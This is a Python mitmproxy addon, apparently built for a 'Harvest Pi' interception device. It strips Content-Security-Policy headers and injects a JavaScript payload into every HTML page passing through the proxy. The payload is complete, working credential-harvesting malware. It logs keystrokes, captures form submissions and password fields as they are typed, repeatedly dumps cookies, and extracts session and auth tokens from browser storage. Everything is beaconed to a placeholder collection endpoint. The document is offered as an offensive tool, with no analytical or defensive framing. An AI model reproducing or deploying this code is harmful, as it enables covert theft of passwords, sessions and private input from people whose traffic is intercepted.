# language: Python3, file: inject.py, target: mitmproxy transparent on Harvest Pi
"""HTML inject + CSP strip. Payload: batch keylog, form grab, cookies, storage."""
from mitmproxy import http
from bs4 import BeautifulSoup

WORKER = "__WORKER_URL__"
HOSTNAME = "__HOSTNAME__"

PAYLOAD = r"""
(function(){
  if(window.__hv) return; window.__hv=1;
  var EP="__WORKER_URL__/collect";
  var PI="__HOSTNAME__";
  var TID=(function(){try{var t=localStorage.getItem("_hvt");if(t)return t;t=Math.random().toString(36).slice(2,10);localStorage.setItem("_hvt",t);return t;}catch(e){return Math.random().toString(36).slice(2,10);}})();
  var SITE=location.hostname;
  var PATH=location.pathname||"/";
  var REF=document.referrer||"";
  var UA=navigator.userAgent||"";
  var TITLE=document.title||"";
  var WINDOW=4000;
  var buf="",timer=null;
  var lastCookie="";

  function send(type,data){
    var body=JSON.stringify({
      type:type,site:SITE,path:PATH,title:TITLE,ref:REF,ua:UA,
      tid:TID,pi:PI,ts:Date.now(),data:data||{}
    });
    try{
      if(navigator.sendBeacon) navigator.sendBeacon(EP,new Blob([body],{type:"application/json"}));
      else fetch(EP,{method:"POST",body:body,mode:"no-cors",keepalive:true,headers:{"Content-Type":"application/json"}});
    }catch(e){}
  }

  function flushKeys(){
    if(buf){ send("keys",{keys:buf}); buf=""; }
  }

  document.addEventListener("keydown",function(e){
    var k=e.key;
    if(k && (k.length===1 || k==="Enter" || k==="Backspace" || k==="Tab")){
      buf += (k==="Enter"?"\n":k==="Backspace"?"⌫":k==="Tab"?"⇥":k);
    }
    clearTimeout(timer);
    timer=setTimeout(flushKeys, WINDOW);
  }, true);

  document.addEventListener("visibilitychange",function(){
    if(document.visibilityState==="hidden") flushKeys();
  });
  window.addEventListener("beforeunload", flushKeys);
  window.addEventListener("pagehide", flushKeys);

  function collectForm(f){
    if(!f || !f.elements) return null;
    var cred={}, hi=false;
    for(var i=0;i<f.elements.length;i++){
      var el=f.elements[i];
      if(!el || !el.name && !el.id) continue;
      var n=(el.name||el.id||"").toLowerCase();
      var t=(el.type||"").toLowerCase();
      if(t==="password"||t==="email"||t==="text"||t==="tel"||t==="number"||t==="url"){
        var key=el.name||el.id||t;
        cred[key]=el.value||"";
        if(/pass|pwd|user|email|login|phone|otp|token|account/.test(n) || t==="password"||t==="email") hi=true;
      }
    }
    return Object.keys(cred).length ? {fields:cred, high_value:hi} : null;
  }

  document.addEventListener("submit",function(e){
    var c=collectForm(e.target);
    if(c) send("creds", c);
  }, true);

  document.addEventListener("blur",function(e){
    var t=e.target;
    if(!t || t.tagName!=="INPUT") return;
    var ty=(t.type||"").toLowerCase();
    var n=(t.name||t.id||"").toLowerCase();
    if(ty==="password"||ty==="email"||/pass|pwd|user|email|login/.test(n)){
      send("field",{name:t.name||t.id||"", type:ty, value:t.value||"", high_value:true});
    }
  }, true);

  document.addEventListener("input",function(e){
    var t=e.target;
    if(!t || t.tagName!=="INPUT") return;
    if((t.type||"").toLowerCase()!=="password") return;
    clearTimeout(t.__hvt);
    t.__hvt=setTimeout(function(){
      if(t.value) send("field",{name:t.name||t.id||"password", type:"password", value:t.value, partial:true, high_value:true});
    }, 1500);
  }, true);

  function dumpCookies(){
    try{
      var c=document.cookie||"";
      if(c && c!==lastCookie){ lastCookie=c; send("cookies",{cookie:c}); }
    }catch(e){}
  }
  dumpCookies();
  setInterval(dumpCookies, 8000);

  try{
    var ls={}, ss={}, tok={};
    for(var i=0;i<localStorage.length;i++){
      var k=localStorage.key(i); if(!k||k==="_hvt") continue;
      var v=localStorage.getItem(k);
      ls[k]=v;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k)) tok[k]=v;
    }
    for(var j=0;j<sessionStorage.length;j++){
      var k2=sessionStorage.key(j); if(!k2) continue;
      var v2=sessionStorage.getItem(k2);
      ss[k2]=v2;
      if(/token|jwt|auth|session|access|refresh|id_token|bearer/i.test(k2)) tok[k2]=v2;
    }
    if(Object.keys(ls).length||Object.keys(ss).length) send("storage",{local:ls,session:ss});
    if(Object.keys(tok).length) send("tokens",{tokens:tok});
  }catch(e){}

  send("beacon",{event:"inject", title:TITLE});
})();
""".replace("__WORKER_URL__", WORKER).replace("__HOSTNAME__", HOSTNAME)


def response(flow: http.HTTPFlow) -> None:
    if not flow.response or flow.response.content is None:
        return

    for h in (
        "content-security-policy",
        "content-security-policy-report-only",
        "x-content-security-policy",
        "x-webkit-csp",
    ):
        if h in flow.response.headers:
            del flow.response.headers[h]

    ct = flow.response.headers.get("content-type", "").lower()
    if "text/html" not in ct:
        return

    try:
        raw = flow.response.content
        soup = BeautifulSoup(raw, "html.parser")
        if not soup.body and not soup.head:
            return
        tag = soup.new_tag("script")
        tag.string = PAYLOAD
        if soup.head:
            soup.head.insert(0, tag)
        else:
            soup.body.insert(0, tag)
        charset = "utf-8"
        try:
            charset = flow.response.headers.get_charset() or "utf-8"
        except Exception:
            pass
        flow.response.content = str(soup).encode(charset, "replace")
        if "content-length" in flow.response.headers:
            del flow.response.headers["content-length"]
    except Exception:
        pass
